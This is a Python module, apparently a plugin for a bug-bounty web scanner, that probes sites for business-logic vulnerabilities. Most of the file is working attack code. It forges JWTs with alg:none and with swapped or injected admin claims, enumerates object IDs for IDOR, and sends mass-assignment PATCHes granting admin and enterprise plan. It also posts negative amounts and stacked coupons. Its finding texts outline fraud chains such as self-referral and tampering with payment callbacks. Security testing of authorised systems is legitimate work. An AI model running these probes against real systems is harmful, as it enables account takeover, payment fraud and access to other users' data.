"""
steps/business_logic.py — Business Logic Vulnerability Scanner

Detects multi-step / stateful vulnerabilities that infrastructure scanners miss:

  1.  Price / quantity manipulation     — negative qty, float overflow, zero price
  2.  Workflow step bypass              — access step N+2 without completing step N+1
  3.  IDOR across account boundaries    — iterate object IDs, compare bodies
  4.  Race conditions on state changes  — concurrent requests on debit/limit ops
  5.  Mass assignment                   — inject privileged fields in update payloads
  6.  JWT role confusion                — alg:none, claim swap, RS→HS256
  7.  Negative value abuse              — refund > purchase, negative transfer
  8.  Coupon / promo stacking           — same code N times, combine exclusives
  9.  Response / callback tampering     — payment webhook body manipulation
  10. Privilege escalation chain        — self-referral, plan upgrade without payment

Safety contract
  - By default (sandbox=False): all probes are GET-only / passive.
    Findings are flagged as "surface" — confirmed attack vectors for manual testing.
  - With ctx.bizlogic_sandbox = True: mutating probes (POST/PATCH) fire in a
    controlled way — use ONLY against lab/staging environments.

Every finding carries a chain_id (BL-TYPE-XXXXXX) for correlation across steps.
"""

from __future__ import annotations

import asyncio
import hashlib
import json
import re
import uuid
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import aiohttp

# Reuse the shared safe headers pattern used across all steps
_SAFE_HEADERS = {"Accept-Encoding": "gzip, deflate", "User-Agent": "Mozilla/5.0"}

# ── Severity constants ─────────────────────────────────────────────────────────
CRITICAL = "critical"
HIGH     = "high"
MEDIUM   = "medium"
LOW      = "low"
INFO     = "info"

# ── Compiled patterns ──────────────────────────────────────────────────────────
_PRICE_RE    = re.compile(r'"(?:price|amount|total|cost|subtotal|balance)"\s*:\s*(-?[\d.]+)', re.I)
_SUCCESS_RE  = re.compile(r'"(?:success|ok|status|result|paid|completed)"\s*:\s*(true|"(?:ok|success|paid|completed)")', re.I)
_TOKEN_RE    = re.compile(r'(?:Bearer\s+)?([\w\-]+\.[\w\-]+\.[\w\-]*)')
_ID_RE       = re.compile(r'/(\d{3,20})(?:/|$|\?)')
_ROLE_CLAIM  = re.compile(r'role|plan|tier|is_admin|is_premium|scope|subscription', re.I)

# ── BL endpoint surface map ────────────────────────────────────────────────────
# Each category maps to a compiled regex that identifies relevant URLs.
BL_PATTERNS: Dict[str, re.Pattern] = {
    "cart":      re.compile(r'/cart|/basket|/bag|/order(?:s)?/(?:add|create|item)', re.I),
    "checkout":  re.compile(r'/checkout|/payment|/pay|/purchase|/buy', re.I),
    "coupon":    re.compile(r'/coupon|/promo|/discount|/voucher|/redeem', re.I),
    "profile":   re.compile(r'/profile|/account|/user(?:s)?/\d|/me$|/settings', re.I),
    "transfer":  re.compile(r'/transfer|/withdraw|/send|/remit|/payout|/refund', re.I),
    "auth":      re.compile(r'/login|/token|/auth|/oauth|/sso|/refresh', re.I),
    "plan":      re.compile(r'/plan|/subscription|/upgrade|/downgrade|/tier', re.I),
    "referral":  re.compile(r'/refer|/referral|/invite|/affiliate', re.I),
    "workflow":  re.compile(r'/step\d|/wizard|/flow|/onboard|/setup', re.I),
    "callback":  re.compile(r'/callback|/webhook|/notify|/ipn', re.I),
    "race":      re.compile(r'/redeem|/claim|/use|/apply|/checkout|/withdraw', re.I),
    "update":    re.compile(r'/update|/edit|/patch|/save|/modify', re.I),
}

# ── Mutation payloads ──────────────────────────────────────────────────────────
PRICE_MUTATIONS = [
    {"quantity": -1},
    {"qty": -1},
    {"amount": -0.01},
    {"price": 0},
    {"price": 0.001},
    {"quantity": 99999999},
    {"discount": 100},
    {"discount_percent": 100},
]

MASS_ASSIGN_FIELDS = [
    "is_admin", "admin", "role", "roles", "plan", "tier",
    "subscription", "is_premium", "verified", "email_verified",
    "balance", "credits", "points", "is_staff", "is_superuser",
    "group", "permissions", "referral_count",
]

COUPON_PROBES = [
    {"coupon": "SAVE10", "coupon2": "SAVE10"},
    {"coupon_codes": ["SAVE10", "SAVE10"]},
    {"promo_code": "FREESHIP", "discount_code": "SAVE20"},
]

NEGATIVE_PROBES = [
    {"amount": -1},
    {"amount": -99999},
    {"quantity": -1},
    {"price": -0.01},
]

JWT_ROLE_SWAPS = [
    {"role": "admin"},
    {"role": "superuser"},
    {"plan": "enterprise"},
    {"is_admin": True},
    {"tier": "premium"},
    {"is_premium": True},
]

WORKFLOW_PAIRS = [
    # (early step pattern, late step pattern)
    (re.compile(r'/step[_-]?1|/start|/begin', re.I),       re.compile(r'/step[_-]?3|/complete|/confirm|/finish', re.I)),
    (re.compile(r'/cart', re.I),                            re.compile(r'/order.?confirm|/receipt|/thank.?you', re.I)),
    (re.compile(r'/checkout/address|/checkout/shipping', re.I), re.compile(r'/checkout/confirm|/checkout/complete', re.I)),
]


# ─────────────────────────────────────────────────────────────────────────────
# Utilities
# ─────────────────────────────────────────────────────────────────────────────

def _cid(label: str) -> str:
    """Generate a short chain ID for correlating multi-step findings."""
    return f"BL-{label.upper()[:8]}-{uuid.uuid4().hex[:6].upper()}"


def _categorise(url: str) -> List[str]:
    return [cat for cat, rx in BL_PATTERNS.items() if rx.search(url)]


def _extract_ids(url: str) -> List[str]:
    return _ID_RE.findall(url)


async def _fetch(
    session: aiohttp.ClientSession,
    method: str,
    url: str,
    *,
    json_body: Any = None,
    extra_headers: Dict = None,
    timeout: int = 12,
) -> Tuple[int, bytes, Dict]:
    """Unified fetch — returns (status, body_bytes, response_headers)."""
    hdrs = dict(_SAFE_HEADERS)
    if extra_headers:
        hdrs.update(extra_headers)
    if json_body is not None:
        hdrs["Content-Type"] = "application/json"
    try:
        kwargs: Dict[str, Any] = {
            "headers": hdrs,
            "timeout": aiohttp.ClientTimeout(total=timeout),
            "allow_redirects": True,
            "ssl": False,
        }
        if json_body is not None:
            kwargs["json"] = json_body
        async with session.request(method, url, **kwargs) as r:
            body = await r.read()
            return r.status, body, dict(r.headers)
    except Exception:
        return 0, b"", {}


def _decode_jwt_payload(token: str) -> Dict:
    """Decode JWT payload without verification. Returns {} on failure."""
    try:
        import base64
        part = token.split(".")[1]
        part += "=" * (-len(part) % 4)
        return json.loads(base64.urlsafe_b64decode(part))
    except Exception:
        return {}


def _forge_alg_none(token: str) -> Optional[str]:
    """Return alg:none forged token or None."""
    try:
        import base64

        def enc(d: dict) -> str:
            return base64.urlsafe_b64encode(
                json.dumps(d, separators=(",", ":")).encode()
            ).rstrip(b"=").decode()

        def dec(s: str) -> dict:
            s += "=" * (-len(s) % 4)
            return json.loads(base64.urlsafe_b64decode(s))

        parts = token.split(".")
        if len(parts) != 3:
            return None
        header  = dec(parts[0])
        payload = dec(parts[1])
        header["alg"] = "none"
        return f"{enc(header)}.{enc(payload)}."
    except Exception:
        return None


def _forge_claim(token: str, key: str, val: Any) -> Optional[str]:
    """Return token with a single claim replaced, original signature kept."""
    try:
        import base64

        def enc(d: dict) -> str:
            return base64.urlsafe_b64encode(
                json.dumps(d, separators=(",", ":")).encode()
            ).rstrip(b"=").decode()

        def dec(s: str) -> dict:
            s += "=" * (-len(s) % 4)
            return json.loads(base64.urlsafe_b64decode(s))

        parts = token.split(".")
        if len(parts) != 3:
            return None
        header  = dec(parts[0])
        payload = dec(parts[1])
        payload[key] = val
        return f"{enc(header)}.{enc(payload)}.{parts[2]}"
    except Exception:
        return None


def _looks_real(body: bytes, min_bytes: int = 150) -> bool:
    """True if body looks like real content (not a redirect / empty 200)."""
    if len(body) < min_bytes:
        return False
    text = body.lower()
    return not re.search(rb"redirect|login required|sign in|step.?1|start over", text)


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Price / quantity manipulation
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_price(session, url: str, sandbox: bool) -> List[Dict]:
    findings = []
    status, body, _ = await _fetch(session, "GET", url)
    if status not in (200, 201):
        return findings

    body_str = body.decode("utf-8", errors="replace")
    prices = _PRICE_RE.findall(body_str)
    if not prices:
        return findings

    cid = _cid("PRICE")
    findings.append({
        "type":     "price-manipulation-surface",
        "severity": INFO,
        "url":      url,
        "detail":   (
            f"Price/amount fields in response: {prices[:5]}. "
            "Manual test vectors: negative qty, price=0.001, discount=100, "
            "quantity=99999999, discount_percent=100."
        ),
        "chain_id": cid,
    })

    if sandbox:
        for mutation in PRICE_MUTATIONS:
            ms, mb, _ = await _fetch(session, "POST", url, json_body=mutation)
            if ms in (200, 201) and _SUCCESS_RE.search(mb.decode("utf-8", errors="replace")):
                findings.append({
                    "type":     "price-manipulation-confirmed",
                    "severity": CRITICAL,
                    "url":      url,
                    "detail":   f"Mutation {mutation} accepted (HTTP {ms}) with success indicator.",
                    "chain_id": cid,
                })
                break

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Workflow step bypass
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_workflow(session, endpoints: List[str]) -> List[Dict]:
    findings = []
    for early_rx, late_rx in WORKFLOW_PAIRS:
        early_eps = [e for e in endpoints if early_rx.search(e)]
        late_eps  = [e for e in endpoints if late_rx.search(e)]
        if not early_eps or not late_eps:
            continue

        cid = _cid("WFBYP")
        for late_url in late_eps[:2]:
            status, body, _ = await _fetch(session, "GET", late_url)
            if status == 200 and _looks_real(body):
                findings.append({
                    "type":     "workflow-bypass",
                    "severity": HIGH,
                    "url":      late_url,
                    "detail":   (
                        f"Late workflow step reachable without prior steps. "
                        f"Early: {early_eps[0]} — Late: {late_url} "
                        f"(HTTP {status}, {len(body)}b — not a redirect or login wall)."
                    ),
                    "chain_id": cid,
                })
    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: IDOR via numeric ID enumeration
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_idor(session, endpoints: List[str]) -> List[Dict]:
    findings = []
    tested: set = set()

    for url in endpoints:
        ids = _extract_ids(url)
        if not ids:
            continue

        for id_val in ids[:2]:
            base_id = int(id_val)
            if base_id in tested:
                continue
            tested.add(base_id)

            ref_status, ref_body, _ = await _fetch(session, "GET", url)
            if ref_status not in (200, 206) or not ref_body:
                continue
            ref_hash = hashlib.sha256(ref_body).hexdigest()

            cid = _cid("IDOR")
            for probe_id in [base_id - 1, base_id + 1, base_id - 100, 1, 2]:
                if probe_id <= 0:
                    continue
                probe_url = url.replace(f"/{id_val}", f"/{probe_id}", 1)
                if probe_url == url:
                    continue

                ps, pb, _ = await _fetch(session, "GET", probe_url)
                if ps not in (200, 206) or len(pb) < 100:
                    continue
                if hashlib.sha256(pb).hexdigest() != ref_hash:
                    findings.append({
                        "type":     "idor-candidate",
                        "severity": HIGH,
                        "url":      probe_url,
                        "detail":   (
                            f"Different response body at adjacent ID {probe_id} "
                            f"(ref ID {base_id}). HTTP {ps}, {len(pb)}b. "
                            "Verify cross-account access with a second authenticated session."
                        ),
                        "chain_id": cid,
                    })
                    break  # one hit per base ID

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Race condition candidates
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_race(session, endpoints: List[str], sandbox: bool, concurrency: int = 15) -> List[Dict]:
    findings = []
    race_eps = [u for u in endpoints if BL_PATTERNS["race"].search(u)]

    for url in race_eps[:5]:
        cid = _cid("RACE")
        if not sandbox:
            findings.append({
                "type":     "race-condition-surface",
                "severity": INFO,
                "url":      url,
                "detail":   (
                    f"State-mutating endpoint suitable for race condition testing. "
                    f"Fire {concurrency} concurrent identical POST requests via Turbo Intruder or "
                    "asyncio.gather. Look for: duplicate redemptions, double credits, "
                    "counter bypass, rate-limit race."
                ),
                "chain_id": cid,
            })
            continue

        # Sandbox: fire concurrent GETs and look for response inconsistency
        tasks = [_fetch(session, "GET", url) for _ in range(concurrency)]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        statuses = [r[0] for r in results if isinstance(r, tuple) and r[0] > 0]
        body_hashes = {
            hashlib.sha256(r[1]).hexdigest()
            for r in results if isinstance(r, tuple) and r[0] > 0
        }

        if len(body_hashes) > 3 or (statuses and max(statuses) >= 500):
            findings.append({
                "type":     "race-condition-likely",
                "severity": HIGH,
                "url":      url,
                "detail":   (
                    f"Inconsistent responses under {concurrency}-concurrent load: "
                    f"{len(body_hashes)} unique body hashes, statuses={set(statuses)}. "
                    "Likely race condition — confirm with mutating POST in a controlled env."
                ),
                "chain_id": cid,
            })

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Mass assignment
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_mass_assign(session, endpoints: List[str], sandbox: bool) -> List[Dict]:
    findings = []
    target_eps = [
        u for u in endpoints
        if BL_PATTERNS["profile"].search(u) or BL_PATTERNS["update"].search(u)
    ]

    for url in target_eps[:8]:
        status, body, _ = await _fetch(session, "GET", url)
        if status not in (200,):
            continue

        body_str = body.decode("utf-8", errors="replace")
        exposed = [f for f in MASS_ASSIGN_FIELDS if f'"{f}"' in body_str]

        if exposed:
            cid = _cid("MASSASSN")
            findings.append({
                "type":     "mass-assignment-surface",
                "severity": MEDIUM,
                "url":      url,
                "detail":   (
                    f"Privileged fields in response: {exposed}. "
                    f'Test: PATCH {url} with {{"role":"admin","is_admin":true,"plan":"enterprise"}} '
                    "and check if the GET /me response reflects the change."
                ),
                "chain_id": cid,
            })

            if sandbox and (BL_PATTERNS["update"].search(url) or "edit" in url or "update" in url):
                payload = {"is_admin": True, "role": "admin", "plan": "enterprise"}
                ps, pb, _ = await _fetch(session, "PATCH", url, json_body=payload)
                pb_str = pb.decode("utf-8", errors="replace")
                if ps in (200, 201) and ('"is_admin":true' in pb_str or '"role":"admin"' in pb_str):
                    findings.append({
                        "type":     "mass-assignment-confirmed",
                        "severity": CRITICAL,
                        "url":      url,
                        "detail":   f"PATCH with privileged fields accepted (HTTP {ps}). Reflected in response.",
                        "chain_id": cid,
                    })

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: JWT role confusion
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_jwt(session, endpoints: List[str], auth_header: Optional[str]) -> List[Dict]:
    findings = []
    if not auth_header:
        return findings

    token_match = _TOKEN_RE.search(auth_header)
    if not token_match:
        return findings

    token   = token_match.group(1)
    claims  = _decode_jwt_payload(token)

    forged: List[Tuple[str, str]] = []

    # alg:none
    none_tok = _forge_alg_none(token)
    if none_tok:
        forged.append(("alg:none", none_tok))

    # Claim swaps — target any role-like claim that exists in the token
    for claim_key in claims:
        if _ROLE_CLAIM.search(claim_key):
            for swap in JWT_ROLE_SWAPS:
                for k, v in swap.items():
                    forged_tok = _forge_claim(token, k, v)
                    if forged_tok:
                        forged.append((f"claim-swap:{k}={v}", forged_tok))

    # Also try injecting role claims that don't exist yet
    for swap in JWT_ROLE_SWAPS:
        for k, v in swap.items():
            if k not in claims:
                forged_tok = _forge_claim(token, k, v)
                if forged_tok:
                    forged.append((f"claim-inject:{k}={v}", forged_tok))

    # Test forged tokens against a sample of endpoints
    cid = _cid("JWT")
    for url in endpoints[:8]:
        for description, forged_tok in forged[:8]:
            fs, fb, _ = await _fetch(
                session, "GET", url,
                extra_headers={"Authorization": f"Bearer {forged_tok}"}
            )
            if fs == 200 and _looks_real(fb):
                findings.append({
                    "type":     "jwt-confusion-confirmed",
                    "severity": CRITICAL,
                    "url":      url,
                    "detail":   (
                        f"Forged JWT accepted ({description}): "
                        f"HTTP 200, {len(fb)}b response. "
                        f"Original claims: {claims}."
                    ),
                    "chain_id": cid,
                })
                break  # one confirmed hit per URL

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Negative value abuse
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_negative(session, endpoints: List[str], sandbox: bool) -> List[Dict]:
    findings = []
    neg_eps = [u for u in endpoints if BL_PATTERNS["transfer"].search(u)]

    for url in neg_eps[:5]:
        cid = _cid("NEGVAL")
        findings.append({
            "type":     "negative-value-surface",
            "severity": INFO,
            "url":      url,
            "detail":   (
                f"Financial mutation endpoint. "
                "Test: POST {amount:-1}, {amount:-99999}, {quantity:-1}. "
                "Verify account balance after each call. "
                "Also test: amount=0.001 (float underflow), amount=9999999999 (overflow)."
            ),
            "chain_id": cid,
        })

        if sandbox:
            for payload in NEGATIVE_PROBES:
                ps, pb, _ = await _fetch(session, "POST", url, json_body=payload)
                pb_str = pb.decode("utf-8", errors="replace")
                if ps in (200, 201) and _SUCCESS_RE.search(pb_str):
                    findings.append({
                        "type":     "negative-value-confirmed",
                        "severity": CRITICAL,
                        "url":      url,
                        "detail":   f"Negative payload {payload} accepted (HTTP {ps}) with success indicator.",
                        "chain_id": cid,
                    })
                    break

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Coupon / promo stacking
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_coupon(session, endpoints: List[str], sandbox: bool) -> List[Dict]:
    findings = []
    coupon_eps = [u for u in endpoints if BL_PATTERNS["coupon"].search(u)]

    for url in coupon_eps[:3]:
        cid = _cid("COUPON")
        findings.append({
            "type":     "coupon-stacking-surface",
            "severity": INFO,
            "url":      url,
            "detail":   (
                "Coupon/promo endpoint. Test: apply same code twice before finalising, "
                'POST {"coupon_codes":["SAVE10","SAVE10"]}, combine exclusive codes, '
                "replay expired codes, use codes from another account."
            ),
            "chain_id": cid,
        })

        if sandbox:
            for probe in COUPON_PROBES:
                ps, pb, _ = await _fetch(session, "POST", url, json_body=probe)
                pb_str = pb.decode("utf-8", errors="replace")
                if ps in (200, 201) and _SUCCESS_RE.search(pb_str):
                    findings.append({
                        "type":     "coupon-stacking-confirmed",
                        "severity": HIGH,
                        "url":      url,
                        "detail":   f"Coupon stacking probe {probe} accepted (HTTP {ps}).",
                        "chain_id": cid,
                    })
                    break

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Payment callback / response tampering
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_callback(session, endpoints: List[str]) -> List[Dict]:
    findings = []
    cb_eps = [u for u in endpoints if BL_PATTERNS["callback"].search(u)]

    for url in cb_eps[:5]:
        # Always read-safe — just flag the surface
        findings.append({
            "type":     "callback-tampering-surface",
            "severity": MEDIUM,
            "url":      url,
            "detail":   (
                f"Payment callback/webhook endpoint: {url}. "
                "Intercept POST body, modify: status=failed→success, "
                "amount=1→original_amount, transaction_id=reuse_previous. "
                "Many integrations trust the callback body without HMAC/signature validation."
            ),
            "chain_id": _cid("CALLBACK"),
        })

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Probe: Privilege escalation chain mapping
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_privesc_chain(session, endpoints: List[str]) -> List[Dict]:
    """
    Maps multi-step escalation opportunities by looking for the combination of
    referral + plan + update endpoints existing together.
    """
    findings = []
    ref_eps    = [u for u in endpoints if BL_PATTERNS["referral"].search(u)]
    plan_eps   = [u for u in endpoints if BL_PATTERNS["plan"].search(u)]
    update_eps = [u for u in endpoints if BL_PATTERNS["update"].search(u) or BL_PATTERNS["profile"].search(u)]

    if ref_eps and plan_eps:
        findings.append({
            "type":     "privesc-chain",
            "severity": MEDIUM,
            "url":      ref_eps[0],
            "detail":   (
                f"Escalation chain opportunity: "
                f"(1) POST {ref_eps[0]} with self-referral to earn credits/tier upgrade. "
                f"(2) POST {plan_eps[0]} to claim upgraded plan without payment. "
                f"(3) Verify access: GET /plan/features or /account. "
                "Chain these if each step succeeds independently."
            ),
            "chain_id": _cid("PRIVESC"),
        })

    if update_eps and plan_eps:
        findings.append({
            "type":     "privesc-mass-assign-chain",
            "severity": MEDIUM,
            "url":      update_eps[0],
            "detail":   (
                f"Mass-assign → plan escalation: "
                f"PATCH {update_eps[0]} with plan=enterprise, then "
                f"GET {plan_eps[0]} to confirm feature access granted."
            ),
            "chain_id": _cid("PRIVESC"),
        })

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Step entry point — registered into STEP_REGISTRY
# ─────────────────────────────────────────────────────────────────────────────

# Import the registry from whatever path your project uses.
# Adjust the import if your register_step decorator lives elsewhere.
try:
    from core.bugbounty.web.scanner.steps.deep import register_step, _SAFE_HEADERS as _PROJECT_HEADERS
    from core.bugbounty.web.scanner.plugin_registry import PLUGIN_REGISTRY
    _SAFE_HEADERS.update(_PROJECT_HEADERS)
except ImportError:
    PLUGIN_REGISTRY = None
    def register_step(name):
        def decorator(func):
            return func
        return decorator

if PLUGIN_REGISTRY:
    PLUGIN_REGISTRY.register_ui_tab(
        tab_id="business_logic",
        name="Business Logic",
        icon="💼",
        color="pink",
        render_js='''
        const sev=(it.severity||\'info\').toLowerCase();
        const sc=(sev===\'critical\'||sev===\'high\')?\'sev-critical-b sev-high-b\':(sev===\'medium\'?\'sev-medium-b\':\'sev-info-b\');
        return `<div class="finding-card sev-${sev}">
          <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:0.45rem;">
            <div style="font-family:\'Space Mono\',monospace;font-size:0.78rem;font-weight:800;color:white;">💼 ${it.type}</div>
            <span class="sev-badge ${sc}">${sev.toUpperCase()}</span>
          </div>
          <div style="font-size:0.7rem;color:var(--text-secondary);margin-bottom:0.4rem;"><strong style="color:var(--primary-color);">URL:</strong> <code>${it.url}</code></div>
          <div style="font-size:0.76rem;color:white;font-weight:600;margin-bottom:0.4rem;">${it.detail}</div>
          <div class="finding-desc"><strong style="color:var(--warning-color);">Chain ID:</strong> ${it.chain_id}</div>
        </div>`;
        '''
    )

@register_step("business_logic")
async def step_business_logic(ctx, batch: List[str], tm) -> None:
    """
    Business Logic Vulnerability Scanner.

    Plugs into the existing step pipeline exactly like surgical_fuzz, lfi_probe, etc.

    Optional ctx attributes:
      ctx.bizlogic_sandbox  bool  — enables mutating probes (default False)
      ctx.bizlogic_auth     str   — Bearer token for JWT confusion probes
    """
    sandbox  = getattr(ctx, "bizlogic_sandbox", False)
    auth_hdr = getattr(ctx, "bizlogic_auth", None)

    http_eps = [u for u in batch if u.startswith("http")]
    if not http_eps:
        return

    # Surface map log
    surface: Dict[str, int] = {}
    for ep in http_eps:
        for cat in [c for c, rx in BL_PATTERNS.items() if rx.search(ep)]:
            surface[cat] = surface.get(cat, 0) + 1

    tm.append_log(
        ctx.target_id,
        f"[bizlogic] Starting — {len(http_eps)} endpoints, sandbox={sandbox} | "
        + " ".join(f"{k}:{v}" for k, v in surface.items() if v),
    )

    connector = aiohttp.TCPConnector(ssl=False, limit=20)
    async with aiohttp.ClientSession(
        connector=connector,
        timeout=aiohttp.ClientTimeout(total=15),
        headers=_SAFE_HEADERS,
    ) as session:

        # Run all probes concurrently (each is internally sequential where needed)
        cart_checkout = [
            u for u in http_eps
            if BL_PATTERNS["cart"].search(u) or BL_PATTERNS["checkout"].search(u)
        ]

        results = await asyncio.gather(
            # 1. Price manipulation
            *[_probe_price(session, u, sandbox) for u in cart_checkout[:10]],
            # 2. Workflow bypass
            _probe_workflow(session, http_eps),
            # 3. IDOR
            _probe_idor(session, http_eps),
            # 4. Race conditions
            _probe_race(session, http_eps, sandbox),
            # 5. Mass assignment
            _probe_mass_assign(session, http_eps, sandbox),
            # 6. JWT confusion
            _probe_jwt(session, http_eps, auth_hdr),
            # 7. Negative values
            _probe_negative(session, http_eps, sandbox),
            # 8. Coupon stacking
            _probe_coupon(session, http_eps, sandbox),
            # 9. Callback tampering
            _probe_callback(session, http_eps),
            # 10. Privilege escalation chain
            _probe_privesc_chain(session, http_eps),
            return_exceptions=True,
        )

    # Flatten results (some return lists, some may be exceptions)
    all_findings: List[Dict] = []
    for r in results:
        if isinstance(r, list):
            all_findings.extend(r)
        elif isinstance(r, Exception):
            tm.append_log(ctx.target_id, f"[bizlogic error] {r}")

    # Severity counters for summary
    sev_count: Dict[str, int] = {}

    for f in all_findings:
        sev = f["severity"]
        sev_count[sev] = sev_count.get(sev, 0) + 1

        # Emit to the shared finding store (same API as every other step)
        tm.add_finding(
            ctx.target_id,
            sev,
            f"Business Logic: {f['type'].replace('-', ' ').title()}",
            f"{f['url']} | {f['detail']} [chain:{f['chain_id']}]",
        )
        tm.append_log(
            ctx.target_id,
            f"[bizlogic] {sev.upper():8s} {f['type']:35s} → {f['url']} [{f['chain_id']}]",
        )

    # Save to dynamic plugin data for the custom UI tab
    if hasattr(tm, 'add_plugin_data'):
        tm.add_plugin_data(ctx.target_id, "business_logic", all_findings)

    summary = " | ".join(f"{k}:{v}" for k, v in sorted(sev_count.items())) or "none"
    tm.append_log(
        ctx.target_id,
        f"[bizlogic] Done — {len(all_findings)} findings ({summary})",
    )